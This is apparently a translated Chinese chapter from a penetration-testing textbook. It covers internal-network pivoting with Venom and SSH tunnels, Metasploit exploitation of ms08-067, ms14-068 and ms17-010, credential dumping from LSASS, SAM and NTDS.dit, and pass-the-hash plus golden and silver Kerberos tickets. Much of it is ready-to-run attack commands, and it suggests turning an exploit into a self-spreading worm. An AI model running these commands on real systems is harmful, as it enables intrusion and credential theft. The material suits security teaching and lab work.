`Venom` 是一款使用 Go 语言开发的多级代理工具，专为渗透测试人员设计，用于连接多个节点，然后利用这些节点作为跳板构建多级代理。渗透测试人员可以轻松使用 `Venom` 将网络流量代理到多层内网，并方便地管理代理节点。

`Venom` 分为 `admin` 和 `agent` 两部分，其核心操作是监听和连接。`admin` 和 `agent` 节点都可以监听或发起连接。（引用自官方 Github 仓库描述 [`​github.​com/​Dliv3/​Venom`](https://github.com/Dliv3/Venom)。）

命令示例如下。

##### (1) 使用 admin 作为服务器

```
###### admin 在本地端口 9999 上监听。
./admin_macos_x64 -lport 9999
###### 节点使用给定的 IP 地址和端口连接到 admin 节点。
./agent_linux_x64 -rhost 192.168.0.103 -rport 9999
```

##### (2) 使用节点作为服务器

```
###### 节点在本地端口 9999 上监听。
./agent_linux_x64 -lport 8888
###### 节点使用给定的 IP 地址和端口连接到另一个节点。
./agent_linux_x64 -rhost 192.168.0.103 -rport 9999
```

一旦获取节点，你可以使用 `goto` 命令进入该节点，并在该节点上执行以下操作。

*   `Listen`，在目标节点上监听端口。
*   `Connect`，允许目标节点连接到给定的服务。
*   `Sshconnect`，建立 SSH 代理服务。
*   `Shell`，启动一个交互式 shell。
*   `Upload`，上传文件；`Download`，下载文件。
*   `Lforward`，本地端口转发。
*   `Rforward`，远程端口转发。

下一步是使用模拟环境进行实际操作。首先，下载 `Venom` 的预编译文件：[`​github.​com/​Dliv3/​Venom/​releases/​download/​v1.​0.​2/​Venom.​v1.​0.​2.​7z`](https://github.com/Dliv3/Venom/releases/download/v1.0.2/Venom.v1.0.2.7z)。

目录结构如下。

```
λ tree /F
Folder PATH List
Volume serial number is 8C06-787E
C:.
│  .DS_Store
│  admin.exe
│  admin_linux_x64
│  admin_linux_x86
│  admin_macos_x64
│  agent.exe
│  agent_arm_eabi5
│  agent_linux_x64
│  agent_linux_x86
│  agent_macos_x64
│  agent_mipsel_version1
└─scripts
        port_reuse.py
```

假设你已成功拿下第一台机器，将编译好的文件上传到目标主机，然后启动服务器。如果目标没有公网地址或存在防火墙，导致你无法直接访问目标端口，则需要建立反向连接，即使用 `admin` 客户端在端口上监听作为待连接的服务器，而 `agent` 节点主动连接到服务器。这样，我们就能绕过任何现有防火墙的限制。所需的命令如下。

在服务器上启用 8888 端口的监听，参见图 12.27。

![Fig. 12.27](img/506531_1_En_12_Fig27_HTML.png)

图 12.27 操作步骤

```
./admin_linux_x64 -lport 8888
```

接下来，在跳板机上运行 `agent` 连接到服务器端，参见图 12.28。

![Fig. 12.28](img/506531_1_En_12_Fig28_HTML.png)

图 12.28 结果

```
agent.exe -rhost 192.168.40.145 -rport 8888
```

在 `admin` 端可以看到连接已建立，进入添加的节点，并列出可用命令，参见图 12.29。

![Fig. 12.29](img/506531_1_En_12_Fig29_HTML.png)

图 12.29 操作步骤

以下部分将解释端口转发的使用，其中包含两种端口转发功能：本地端口转发和远程端口转发。

本地端口转发是将本地（`admin` 节点）端口转发到目标节点上的端口。例如，要将本地端口 80 上的 Web 服务转发到目标节点的 80 端口，命令如下。

```
lforward 127.0.0.1 80 80
```

然后就可以在目标节点的 80 端口上访问该 Web 服务，参见图 12.30。

![Fig. 12.30](img/506531_1_En_12_Fig30_HTML.png)

图 12.30 结果

远程端口转发是将远程节点上的端口转发到本地端口。例如，将目标节点上先前开放的 80 端口转发到 `admin` 节点的 8080 端口，命令如下。

```
rforward 192.168.40.147 80 8080
```

访问本地端口 8080 即可访问目标节点的 80 端口，参见图 12.31。

![Fig. 12.31](img/506531_1_En_12_Fig31_HTML.png)

图 12.31 结果

当然，也可以转发内网中其他机器的端口，例如无法直接访问的 `192.168.115.129`。但现在我们可以使用以下命令将其 `smb` 端口转发到本地的 445 端口。

```
rforward 192.168.115.129 445 445
```

然后就可以在本地端口 445 上访问来自 `192.168.115.129` 的 `smb` 服务，如图 12.32 所示。

![Fig. 12.32](img/506531_1_En_12_Fig32_HTML.png)

图 12.32 结果

#### 2. SSH

在某些场景下，`SSH` 中的端口转发非常方便且稳定。具体操作方法如下。读者可以自行在本地测试。

##### (1) 本地转发

本地访问 `127.0.0.1:port1` 即是访问 `host:port2`，命令如下。

```
ssh -CfNg -L port1:127.0.0.1:port2 user@host
```

##### (2) 远程转发

访问 `host:port2` 即是访问 `127.0.0.1:port1`，命令如下。

```
ssh -CfNg -R port2:127.0.0.1:port1 user@host
```

### 12.2.2 Socks 代理

`Socks` 是一种连接两个端系统的代理服务，默认监听在 1080 端口，支持多种协议，包括 `HTTP`、`HTTPS`、`SSH` 等类型的请求。`Socks` 分为 `Socks4` 和 `Socks5`，`Socks4` 仅支持 `TCP`，而 `Socks5` 支持 `TCP/UDP` 和各种认证协议。

`Socks` 代理在实际渗透测试中应用广泛，与端口转发相比，它能帮助我们更快、更便捷地访问目标内网上的各种服务资源。

#### 1. 使用 SSH 作为 Socks 代理

以下 `1.1.1.1` 均假设为个人服务器的 IP 地址，运行在本地。

```
ssh -qTfnN -D 1080 root@1.1.1.1
```

最终，本地 `127.0.0.1` 上会开放 1080 端口，然后连接到代理服务器 `1.1.1.1`。

在渗透测试中，如果你能获取到 `SSH` 密码，并且 `SSH` 端口对公网开放，你可以使用上述命令轻松执行 `Socks` 代理。然而，在很多情况下无法直接连接到 `SSH`，因此可以遵循以下步骤。

##### (1)

在你自己的服务器上，将 `/etc/ssh/sshd_config` 文件中的 `GatewayPorts` 修改为 “yes”，这样本地监听器就会监听在 `0.0.0.0:8080` 而不是 `127.0.0.1:8080`，从而可以在公网上访问。

##### (2)



在目标机器上执行命令 `ssh -p 22 -qngfNTR 6666:localhost:22 root@1.1.1.1`，将端口 22 转发到目标机器的 `1.1.1.1:6666`。

3.  (3)

    在个人服务器 `1.1.1.1` 上执行命令 `ssh -p 6666 -qngfNTD 6767 root@1.1.1.1`，通过 `1.1.1.1` 的端口 6666（即目标机器的端口 22）建立 SSH 连接，最终映射出端口 6767。

4.  (4)

    然后，你可以使用 `1.1.1.1.1:6767` 作为代理来访问目标网络。

5.  2.

    Venom 作为 Socks 代理。

Venom 也可以启动一个 Socks 代理服务器，其过程非常简单，因为我们不必在每台主机上手动执行监听和转发。同样，我们需要控制第一台机器，上传代理程序，并主动连接到服务器。节点连接后，使用 `goto [node id]` 命令进入该节点，然后使用 `socks 1080` 命令开启一个本地 Socks5 服务端口。该端口代理的是目标节点的网络，通过 1080 端口的请求将通过目标节点转发，从而实现代理功能。开启端口后，你可以使用 `proxychains` 来代理命令行程序。这里你需要在路径 `/etc/proxychains.conf` 中配置代理端口，并将端口地址添加到配置文件的最后一行，参见图 12.33。

![](img/506531_1_En_12_Fig33_HTML.png)

图 12.33

操作步骤

然后，你可以通过 Socks5 代理访问内网上的其他主机，如图 12.34 所示。

![](img/506531_1_En_12_Fig34_HTML.png)

图 12.34

结果

如果无法访问其他主机服务，请记得关闭 Windows 防火墙。

## 12.3 已知漏洞利用

本节将介绍 Metasploit 中一些典型的漏洞利用、其影响版本以及使用演示。建议读者更新 Metasploit 以获取最新的漏洞利用。

### 12.3.1 ms08-067

`ms08-067` 是一个非常古老的漏洞，Windows Server 服务在处理特制的 RPC 请求时存在缓冲区溢出。远程攻击者可以通过发送恶意的 RPC 请求触发此漏洞，导致用户系统被完全控制，并以 SYSTEM 权限执行任意命令。对于 Windows 2000/XP 和 Windows Server 2003，此漏洞可以在无需认证的情况下被利用。

首先，使用 `smb_version` 模块确定目标的系统版本，参见图 12.35。如果版本是 Windows XP SP3，则使用 `exploit/windows/smb/ms08_067_netapi` 模块尝试攻击并配置参数。这里使用了 `proxychains` 来代理 Metasploit，因此你需要使用一个具有主动 TCP 连接的 payload，参见图 12.36。

![](img/506531_1_En_12_Fig35_HTML.png)

图 12.35

结果

![](img/506531_1_En_12_Fig36_HTML.png)

图 12.36

攻击操作步骤

然后，我们可以使用 `mimikatz` 来读取密码，参见图 12.37。

![](img/506531_1_En_12_Fig37_HTML.png)

图 12.37

使用 `mimikatz` 读取密码

meterpreter 操作可以在以下资源中找到：[`​www.​offensive-security.​com/​metasploit-unleashed/​meterpreter-basics/​`](https://www.offensive-security.com/metasploit-unleashed/meterpreter-basics/)

### 12.3.2 ms14-068

`ms14-068` 漏洞攻击的防御检测方法已经很成熟，Kerberos 认证知识将在第 12.5.2.1 节中描述。由于 Kerberos 本身没有权限检查机制，微软在实现 Kerberos 协议时加入了 PAC（特权属性证书），其中记录了用户信息和权限。KDC 和服务器根据 PAC 中的权限信息来限制用户的访问。该漏洞的根本原因是 KDC 允许用户伪造 PAC，然后使用指定的算法对其进行加密和解密，并发送带有伪造高权限用户 PAC 的 TGS-REQ 请求，从而返回的票据具有高权限。该漏洞影响以下版本：Windows Server 2003、Windows Server 2008、Windows Server 2008 R2、Windows Server 2012、Windows Server 2012 R2。

当然，此漏洞有前提条件：一个有效的域用户和密码、域用户的 sid、域控制器的地址，以及 Windows 7 或更高版本。注意操作系统要求是 Windows 7 或更高版本，因为 Windows XP 不支持导入票据，如果攻击者在 Linux 机器上中继，也可以忽略此要求。

以下是使用 impacket 包（[`​github.​com/​SecureAuthCorp/​impacket`](https://github.com/SecureAuthCorp/impacket)）中的 `goldenPac.py` 的一个示例，使用图 12.38 所示的参数。以我参加过的比赛为例；命令如下：

![](img/506531_1_En_12_Fig38_HTML.png)

图 12.38

使用方法

```
python goldenPac.py web.lctf.com/buguake:xdsec@lctf2018@sub-dc.web.lctf.com -dc-ip 172.21.0.7-target-ip 172.21.0.7 cmd
```

最终执行结果类似于图 12.39。

![](img/506531_1_En_12_Fig39_HTML.png)

图 12.39

结果

### 12.3.3 ms17-010

ShadowBroker 发布了 NSA 工具的永恒之蓝模块，该模块在网络上已被广泛分析，此处不再赘述，仅在适当环境中进行演示。受影响版本如下。

1.  (1)

    需要凭据的版本：Windows 2016 X64、Windows 10 Pro Build 10240 X64、Windows 2012 R2 X64、Windows 8.1 X64、Windows 8.1 X86。

2.  (2)

    不需要凭据的版本：Windows 2008 R2 SP1 X64、Windows 7 SP1 X64、Windows 2008 SP1 X64、Windows 2003 R2 SP2 X64、Windows XP SP2 X64、Windows 7 SP1 X86、Windows 2008 SP1 X86、Windows 2003 SP2 X86、Windows XP SP3 X86、Windows 2000 SP4 X86。

请注意，某些系统需要认证，这涉及到匿名用户（空会话）访问命名管道的考虑，因为较新版本的 Windows 默认配置限制了匿名访问。从 Windows Vista 开始，默认设置不允许匿名访问任何命名管道，从 Windows 8 开始，默认设置不允许匿名访问 `IPC $` 共享。首先使用 `scanner/smb/smb_ms17_010` 扫描目标机器是否存在永恒之蓝漏洞，参见图 12.40。

![](img/506531_1_En_12_Fig40_HTML.png)

图 12.40

结果

这里我们也推荐 [`​github.​com/​worawit/​MS17-010`](https://github.com/worawit/MS17-010)，它功能更全面，因为测试的目标版本较低，所以使用 `zzz_exploit.py`，并修改其 `smb_pwn` 函数，该函数默认行为是在 C 盘创建一个 TXT 文件，而我们需要将其修改为执行命令或上传可执行文件，如图 12.41 所示。

![](img/506531_1_En_12_Fig41_HTML.png)

图 12.41

Python 代码

然后，使用 Metasploit 生成一个名为 `bind86.exe` 的可执行文件，并将其放置在脚本执行目录中。同时，你应该让 Metasploit 开始监听后门连接（参见图 12.42），然后执行漏洞利用脚本以获取目标会话。

![](img/506531_1_En_12_Fig42_HTML.png)

图 12.42

结果



这仅仅是`zzz_exploit`使用方法的演示。建议读者阅读 Python 脚本以发现其他利用方式，例如将其编写为 MS17010 蠕虫、编译成 EXE 文件并实现自动传播。

## 12.4 获取认证凭据

收集内网身份凭据通常是横向移动的前提条件，当获得有效的身份凭据时，横向移动会变得更加便捷。以下是一些获取 Windows 认证凭据的常见方法。

### 12.4.1 获取明文身份凭据

明文密码是用户在日常生活中最常见的身份凭据。在 Windows 认证机制中，许多程序会以各种形式将明文保存在主机中。以下是攻击者获取明文密码的常用方法列表。

#### 12.4.1.1 LSA Secrets

LSA Secrets 是 Windows 本地安全机构（LSA）中使用的一种特殊保护机制，用于存储重要的用户信息，它作为管理系统的本地安全策略，负责审计、认证、用户登录系统以及存储私有数据。敏感的用户和系统数据存储在 LSA Secrets 注册表中，只有系统管理员权限才能访问。

1.  (1)

    LSA Secrets 的位置

LSA Secrets 在系统中以注册表的形式存储在（参见图 12.43）：`HKEY_LOCAL_MACHINE/Security/Policy/Secrets`。其权限设置为仅允许系统组中的用户拥有所有权限。

![](img/506531_1_En_12_Fig43_HTML.png)

图 12.43

LSA Secrets

当添加管理员访问权限并重新打开 regedit 工具时，将显示子目录 LSA Secrets（参见图 12.44）。

*   `$MACHINE.ACC`：关于域认证的信息。

*   `DefaultPassword`：存储自动登录开启时的加密密码。

*   `NL$KM`：用于加密缓存域密码的密钥。

*   `L$RTMTIMEBOMB`：存储用户最后活跃的日期。

此位置包含加密用户的密码。但是，其密钥存储在父路径`Policy`中。

1.  2.

    如何获取明文密码

2.  (1)

    模拟场景并设置自动登录。

来自 sysinternals 工具套件的 AutoLogon 可以轻松设置自动登录相关信息（参见图 12.45）。更多详情请参阅网页[`​docs.​microsoft.​com/​en-us/​sysinternals/​downloads/​autologon`](https://docs.microsoft.com/en-us/sysinternals/downloads/autologon)。

1.  (2)

    复制注册表项

需要复制的注册表项是`HKEY_LOCAL_MACHINE\SAM`、`HKEY_LOCAL_MACHINE\ SECURITY`、`HKEY_LOCAL_MACHINE\SYSTEM`。

![](img/506531_1_En_12_Fig44_HTML.png)

图 12.44

LSA Secrets

![](img/506531_1_En_12_Fig45_HTML.png)

图 12.45

结果

使用系统自带的命令复制注册表项（需要管理员权限），执行以下命令。

```
C:\> reg.exe save hklm\sam C:\sam.save
C:\> reg.exe save hklm\security C:\security.save
C:\> reg.exe save hklm\system C:\system.save
```

将三个导出的文件放入`Impacket\examples`文件夹，并使用 Impacket 的`secretsdump`脚本加载它们。

```
secretsdump.py -sam sam.save -security security.save -system system.save LOCAL
```

在返回结果中（参见图 12.46），你可以看到明文密码出现在`DefaultPassword`条目中。返回结果中的其他重要项目将在后面描述。

![](img/506531_1_En_12_Fig46_HTML.png)

图 12.46

结果

有关 LSA 的更多详细信息，感兴趣的读者可以自行前往 MSDN 查找：[`​docs.​microsoft.​com/​`](https://docs.microsoft.com/) en-us/windows/desktop/secauthn/lsa-authentication。

#### 12.4.1.2 LSASS 进程

LSASS（本地安全机构子系统服务）用于执行 Windows 系统安全策略。为了支持 WDigest 和 SSP 认证，LSASS 使用明文存储用户身份凭据。在 2016 年，微软发布了补丁`KB2871997`以防止滥用此功能，但该补丁仅提供了是否在内存中存储明文密码的选项，并非完全防御攻击。Windows Server 2012 R2-2016 默认禁用 WDigest。其注册表位置为：`HKEY_LOCAL_MACHINE\CurrentControlSet\ Control\SecurityProviders\WDigest`。如果`UseLogonCredential`的值设置为 0，则明文密码不会存储在内存中，否则明文密码将存储在内存中。

事实上，当攻击者拥有足够权限时，完全有可能修改其内容。当值成功修改后，用户下次登录时，新策略将生效。

LSASS（本地安全认证子系统服务）是 Windows 操作系统的一个内部程序，作为进程运行并工作，负责 Windows 系统安全策略。

LSASS 作为进程运行，我们需要获取其进程的内存。有两种方法可以做到这一点。

1.  (1)

    使用 mimikatz

使用 mimikatz 提取密码，命令如下，结果如图 12.47 所示。

![](img/506531_1_En_12_Fig47_HTML.png)

图 12.47

结果

```
mimikatz “sekurlsa::logonPasswords “ “full” “exit”
```

1.  (2)

    使用 procdump

使用 procdump 转储 lsass 进程，命令如下，结果如图 12.48 所示。

![](img/506531_1_En_12_Fig48_HTML.png)

图 12.48

结果

```
procdump.exe -accepteula -ma lsass.exe c:\windows\temp\lsass.dmp 2>&1
```

使用 mimikatz 从转储文件中提取密码，命令如下。

```
sekurlsa::minidump lsass.dmp
sekurlsa::logonPasswords full
```

使用 mimikatz 提取很方便，但它已经出现在大多数杀毒软件的查杀名单中。建议优先使用 procdump 转储进程，然后在本地离线提取密码。

#### 12.4.1.3 LSASS 保护绕过

由于 LSASS 容易受到内存转储的攻击，微软在 Windows Server 中添加了 LSASS 保护机制，以保护其免受转储攻击。保护机制开关位于注册表地址：`HKEY_LOCAL_MACHINE\SYSTEM\ CurrentControlSet\Lsa`。

该值称为`RunAsPPL`（32 位浮点类型），需要由管理员添加并设置为 1，重启后生效（参见图 12.49）。可以使用 mimikatz 提供的驱动程序，通过以下命令序列强制移除此机制，结果如图 12.50 所示。

![](img/506531_1_En_12_Fig49_HTML.png)

图 12.49

攻击步骤

![](img/506531_1_En_12_Fig50_HTML.png)

图 12.50

结果

```
Mimikatz> privilege::debug # 提升至系统权限
Mimikatz> ! + # 加载驱动程序
Mimikatz> !processprotect /process:lsass.exe /remove # 使用驱动程序移除进程保护
Mimikatz> sekurlsa::logonpasswords # 从内存中提取密码
```

#### 12.4.1.4 凭据管理器



凭据管理器存储 Windows 登录凭据，例如用户名、密码和地址，Windows 可以将这些数据保存下来，以便在本地计算机、同一网络上的另一台计算机、服务器或网站等处稍后使用。这些数据可以被 Windows 本身或文件资源管理器、Microsoft Office 等应用程序和程序使用（参见图 12.51）。
![](img/506531_1_En_12_Fig51_HTML.png)

图 12.51

凭据管理器

可以直接使用`mimikatz`获取（参见图 12.52）。
![](img/506531_1_En_12_Fig52_HTML.png)

图 12.52

结果

```
Mimikatz> privilege::debug
Mimikatz> sekurlsa::credman
```

#### 12.4.1.5 使用 Lazange 在文件中查找凭据

Lazange 是一款出色的工具，用于收集此机器的信息。它尝试收集多个维度的凭据信息，包括浏览器、聊天软件、数据库、游戏、Git、邮件、Maven、内存、Wi-Fi、系统凭据，并且支持 Windows、Linux 和 Mac 系统。命令参数说明参见图 12.53。结果如图 12.54 所示。
![](img/506531_1_En_12_Fig53_HTML.png)

图 12.53

演示

![](img/506531_1_En_12_Fig54_HTML.png)

图 12.54

结果

### 12.4.2 获取哈希身份凭据

#### 12.4.2.1 从 SAM 数据库获取本地用户哈希凭据

SAM（安全账户管理器）数据库是 Windows 系统存储本地用户身份凭据的地方，存储在 SAM 数据库中的凭据采用 NTLM 哈希格式。SAM 存储在注册表中，位置是`HKEY_ LOCAL_MACHINE\SAM`。需要系统权限才能从数据库中获取任何信息。

获取 NTLM 哈希有两种具体方法。

1.  在目标机器上获取 NTLM 哈希。

Mimikatz 命令如下。
```
Mimikatz> privilege::debug
Mimikatz> token::elevate
Mimikatz> lsadump::sam
```

2.  在目标机器上导出 SAM 数据库并在本地解析。

以下两种导出方法都需要以管理员权限运行。

(1) 使用 CMD 命令。

```
reg save HKLM\sam sam
reg save HKLM\system system
```

(2) 使用 Powershell。

所需的 Powershell 脚本位于以下地址：[`​github.​com/​PowerShellMafia/​PowerSploit/​blob/​master/​Exfiltration/​Invoke-NinjaCopy.​ps1`](https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/Invoke-NinjaCopy.ps1)。命令如下。
```
Powershell>Invoke-NinjaCopy -Path "C:\Windows\System32\config\SYSTEM" -LocalDestination "C:\windows\temp\system"
Powershell>Invoke-NinjaCopy -Path "C:\Windows\System32\config\SAM" -LocalDestination "C:\windows\temp\sam"
```
然后通过两种方式从本地 SAM 中提取 NTLM 哈希。

(1) 使用 Mimikatz，命令如下。

```
Mimikatz> lsadump::sam /sam:sam /system:system
```

(2) 使用 Impacket，命令如下。

[`github.com/SecureAuthCorp/impacket/blob/master/examples/secretsdump.py`](https://github.com/SecureAuthCorp/impacket/blob/master/examples/secretsdump.py)
```
Python secretsdump.py -sam sam.save -system system.save LOCAL
```

#### 12.4.2.2 通过域控制器的 NTDS.dit 文件

就像本地机器的 SAM 一样，NTDS.dit 是存储域用户身份凭据的数据库，位于域控制器上。在 Windows Server 2019 中，路径是`C:\Windows\System32\ntds.dit`，在较低版本中是`C:\Windows\NTDS\NTDS.dit`。成功获取域控制器的管理员访问权限后，就可以获取所有用户的身份凭据，这些凭据可用于在后续阶段维持权限。

有两种方法可以检索存储的身份凭据。

1.  远程提取

使用 impacket 中的`secretsdump.py`脚本，通过 dcsync 远程提取密码哈希，命令如下。
```
secretsdump.py -just-dc administrator:P@ssword@192.168.40.130
```
结果如图 12.55 所示。
![](img/506531_1_En_12_Fig55_HTML.png)

图 12.55

结果

2.  本地提取

(1) 将 ntds.dit 下载到本地，使用 impacket 解析提取

由于 ntds.dit 需要使用 SYSTEM 中的 bootKey 进行解析，因此需要下载 SYSTEM 文件。这些文件不能直接复制，但我们可以使用 VSS 卷影副本脚本复制它们：[`​github.​com/​samratashok/​nishang/​blob/​master/​Gather/​Copy-VSS.​ps1`](https://github.com/samratashok/nishang/blob/master/Gather/Copy-VSS.ps1)。
此脚本将 SAM、SYSTEM 和 ntds.dit 直接复制到用户可控的位置，参见图 12.56。
![](img/506531_1_En_12_Fig56_HTML.png)

图 12.56

C:\temp 中的结果

impacket 中的`secretsdump.py`脚本实现了使用 system 中的 boot key 从 ntds.dit 中提取密码哈希的功能，命令如下（结果参见图 12.57）。
![](img/506531_1_En_12_Fig57_HTML.png)

图 12.57

结果

```
python secretsdump.py -ntds /tmp/ntds.dit -system /tmp/system.hiv LOCAL
```

(2) 使用 mimikatz

Mimikatz 使用 dcsync 功能从本地（域控制器）ntds.dit 数据库中检索存储的哈希。命令如下（结果参见图 12.58）。
![](img/506531_1_En_12_Fig58_HTML.png)

图 12.58

结果

```
lsadump::dcsync /domain:lz1y.lab /all /csv
```

## 12.5 横向移动

在渗透测试中，我们经常会遇到域。这里介绍了两种在 Windows 横向移动中常用的技术，包括其涉及的原理以及如何利用它们。测试环境如下。

(1) 域控制器。

*   操作系统：Windows Server 2012 R2 X64。
*   域：[scanf.​com](http://scanf.com)。
*   IP 地址：172.16.20.10。

(2) 域主机。

*   操作系统：Windows Server 2012 R2 X64。
*   域：[scanf.​com](http://scanf.com)。
*   IP 地址：172.16.20.20。

### 12.5.1 哈希传递

在进行哈希传递之前，你需要了解 Windows 中 LM 哈希、NTLM 哈希和 Net NTLM 哈希之间的区别。

(1) LM 哈希：仅用于旧版 Windows 系统（如 Windows XP/2003 或更低版本）进行身份验证。为了确保系统兼容性，Microsoft 在 Windows Vista 之后的操作系统中仍然保留了它，但默认情况下禁用 LM 身份验证，LM 身份验证协议基本被淘汰，使用 NTLM 进行身份验证。

(2) NTLM 哈希：主要用于 Windows Vista 及更新的系统，NTLM 是一种网络身份验证协议，在身份验证过程中需要 NTLM 哈希作为凭据。在本地身份验证过程中，用户输入的明文密码被加密并转换为 NTLM 哈希，与系统 SAM 文件中的 NTLM 哈希进行比较。捕获后，可直接用于哈希传递或在 objectif-securite 中破解，参见图 12.59。

(3) Net NTLM 哈希：主要用于各种网络身份验证。由于加密方式不同，它衍生出不同的版本，如 NetNTLMv1、NetNTLMv1ESS、NetNTLMv2。几乎所有通过钓鱼等方式窃取的哈希都是这种类型。请注意，Net NTLM 哈希不能直接用于哈希传递，但可以通过 smb 中继进行利用。

当然，这三种哈希都可以通过暴力破解来破解，如果硬件支持 Hashcat，破解速度将非常惊人。
![](img/506531_1_En_12_Fig59_HTML.png)

图 12.59

Objectif-securite 网站




在进行内网渗透时，当我们获取到一个用户的 NTLM 哈希值，虽然无法得到明文密码，但仍然可以通过哈希传递进行利用。需要注意的是，微软在 2014 年 5 月 13 日发布了针对哈希传递的补丁 KB2871997，该补丁用于禁用本地管理员账户的远程连接，使得本地管理员无法在远程主机上以本地管理员权限执行`wmi`、`psexec`等操作。然而，在实际测试中发现，除了默认的管理员（sid 500）账户外，普通的哈希传递已不再有效，即使重命名该账户，它仍然可以执行哈希传递攻击。

*   参考页面：[`​www.​pwnag3.​com/​2014/​05/​what-did-microsoft-just-break-with.​html`](http://www.pwnag3.com/2014/05/what-did-microsoft-just-break-with.html)。

以下是在预配置环境中的演示，假设读者已掌握 Windows Server 2012 R2 Active Directory 配置。已知信息：用户，`scanf`；域，`scanf`；NTLM，`cb8a428385459087a76793010d60f5dc`。参见图 12.60，使用 cobaltstrike 在测试机上植入后门，然后执行以下命令。

![](img/506531_1_En_12_Fig60_HTML.png)

图 12.60

攻击步骤

```
pth [DOMAIN\user] [NTLM hash]
```

然后测试是否可以访问域控制器，其中`scanf`账户是域管理员。如图 12.61 所示，可以成功访问。

![](img/506531_1_En_12_Fig61_HTML.png)

图 12.61

结果

### 12.5.2 票据传递

#### 12.5.2.1 Kerberos 认证

在介绍票据传递之前，需要简要介绍 Kerberos 协议。在域环境中，Kerberos 协议用于身份验证，图 12.62 展示了一个简单的认证过程。

![](img/506531_1_En_12_Fig62_HTML.png)

图 12.62

认证过程

*   `KDC`（密钥分发中心）：包含`AS`和`TGS`服务的密钥分发中心。
*   `AS`（认证服务）：认证服务。
*   `TGS`（票据授予服务）：票据授予服务。
*   `TGT`（票据授予票据）：认证后，此文件由认证服务的密钥分发中心（`KDC`）子系统授予用户，用于保护数据流量。它存储在内存中，默认有效期为 10 小时。

通常，域控制器就是`KDC`，它使用`krbtgt`账户的 NTLM 哈希作为密钥，而`krbtgt`账户注册了一个`SPN`（服务主体名称）。`SPN`是服务使用 Kerberos 进行身份验证的网络中的唯一标识符，它由服务类、主机名和端口组成。在域中，所有机器名称默认都注册为`SPN`，访问`SPN`时会自动使用 Kerberos 身份验证，这就是为什么使用域管理员访问域中的其他机器不需要账户密码。

用户输入密码后，进行身份验证（参见图 12.62），过程如下。

1.  (1) `AS-REQ`：使用从密码转换而来的 NTLM 哈希作为密钥加密时间戳，并将密文作为凭据向`AS`发起请求（包括明文用户名）。
2.  (2) `AS-REP`：`KDC`使用对应用户的 NTLM 哈希解密请求，如果解密正确，则返回使用`KDC`密钥（`krbtgt`哈希）加密的`TGT`票据。
3.  (3) `TGS-REQ`：用户使用返回的`TGT`票据向`KDC`发起针对特定服务的请求。
4.  (4) `TGS-REP`：使用`KDC`密钥解密请求，如果结果正确，则使用目标服务的账户哈希加密`TGS`票据并返回（无需权限验证，只要`TGT`票据正确就返回`TGS`票据）。
5.  (5) `AP-REQ`：用户将`TGS`票据发送给服务。
6.  (6) `AP-REP`：服务使用自己的 NTLM 哈希解密`ST`。

票据传递的原理是获取票据并将其导入内存，从而可以模拟用户以获得访问权限。接下来，我们将介绍两种常用票据的生成和使用。

#### 12.5.2.2 黄金票据

每个用户的票据都使用`krbtgt`的 NTLM 哈希加密，如果我们拥有`krbtgt`的哈希，就可以为任意用户伪造票据。当我们获得域控制器的访问权限时，可以使用`krbtgt`的哈希和`mimikatz`为任意用户生成票据，这被称为黄金票据。由于它是伪造的`TGT`，因此不与`KDC`的`AS`通信，而是作为`TGS-REQ`的一部分发送到域控制器以获取服务票据，参见图 12.63。

![](img/506531_1_En_12_Fig63_HTML.png)

图 12.63

认证过程

前提条件：域名、域 SID、域`krbtgt`哈希（`aes256`和 NTLM 哈希均可）、要伪造的用户 ID。

1.  (1) 导出`Krbtgt`的哈希

在域控制器或域内任何具有域管理权限的主机上执行，参见图 12.64。

![](img/506531_1_En_12_Fig64_HTML.png)

图 12.64

攻击步骤

```
mimikatz log "lsadump::dcsync /domain:scanf.com /user:krbtgt"
```

生成黄金票据的命令如下（结果参见图 12.65）。

![](img/506531_1_En_12_Fig65_HTML.png)

图 12.65

结果

```
mimikatz "kerberos::golden /user:scanfsec /domain:scanf.com /sid:sid /krbtgt:hash /endin:480/renewmax:10080 /ptt
```

参考页面上有使用上述命令的详细帮助，因此这里不再赘述。使用黄金票据时需要考虑以下几个方面。

*   域 Kerberos 策略默认信任票据的过期时间。
*   `krbtgt`密码已连续更改两次，黄金票据将失效。
*   黄金票据可以在任何能与域控制器通信的主机上生成和使用。
*   `KDC`在导入后的前 20 分钟内不检查票据中用户的有效性。
*   参考页面：https:[/​/​github.​com/​gentilkiwi/​mimikatz/​wiki/​module-~-kerberos](https://github.com/gentilkiwi/mimikatz/wiki/module-~-kerberos)。

#### 12.5.2.3 白银票据

白银票据是使用伪造的`TGS`票据来访问特定服务器上的服务。通信流程如图 12.66 所示，其优点在于只有用户和服务通信，不与域控制器（`KDC`）通信，且域控制器上没有日志，可作为权限维持的后门。

![](img/506531_1_En_12_Fig66_HTML.png)

图 12.66

通信流程

黄金票据和白银票据的区别如表 12.1 所示。

表 12.1

黄金票据和白银票据的区别

|   | 黄金票据 | 白银票据 |
| --- | --- | --- |
| 权限 | 伪造`TGT`以访问任何 Kerberos 服务。 | 伪造`TGS`，仅访问指定服务。 |
| 加密方式 | 使用`krbtgt`的哈希加密 | 使用服务账户（计算机账户）的哈希加密。 |
| 认证过程 | 需要与域控制器通信 | 无需与域控制器通信 |

换句话说，如果你手中有白银票据，就可以跳过`KDC`认证，直接使用指定的服务。可以使用白银票据访问的服务列表如表 12.2 所示。

表 12.2

可以使用白银票据访问的服务

| 服务类型 | 服务名称 |
| --- | --- |
| WMI | `HOST`，`PRCSS` |





| PowerShell 远程管理 | HOST, HTTP |
| WinRM | HOST, HTTP |
| 计划任务 | HOST |
| Windows 文件共享 | CIFS |
| LDAP | LDAP |
| Windows 远程管理工具 | RPCSS, LDAP, CIFS |

假设你已经获得了域控制器的权限，并且在权限丢失时恰好能够与域控制器通信。因此，你需要访问域控制器上的 CIFS 服务（用于 Windows 主机之间的文件共享）以重新获得权限。生成银票（Silver Ticket）需要以下信息：`/domain`、`/sid`、`/target`（目标服务器的完整域名，在本例中为域控制器的完整名称）、`/service`（需要在目标服务器上访问的服务，此处为 CIFS）、`/rc4`（域控制器上任何计算机账户的 NTLM 哈希）、`/user`（要伪造的用户名，可以指定任意用户）。假设之前已在域控制器上执行了以下命令以获取所需信息，如图 12.67 所示。

![Fig. 12.67](img/506531_1_En_12_Fig67_HTML.png)

**图 12.67**

结果

```
mimikatz log "sekurlsa::logonpasswords"
```

使用 Mimikatz 生成并导入银票，使用以下命令。

```
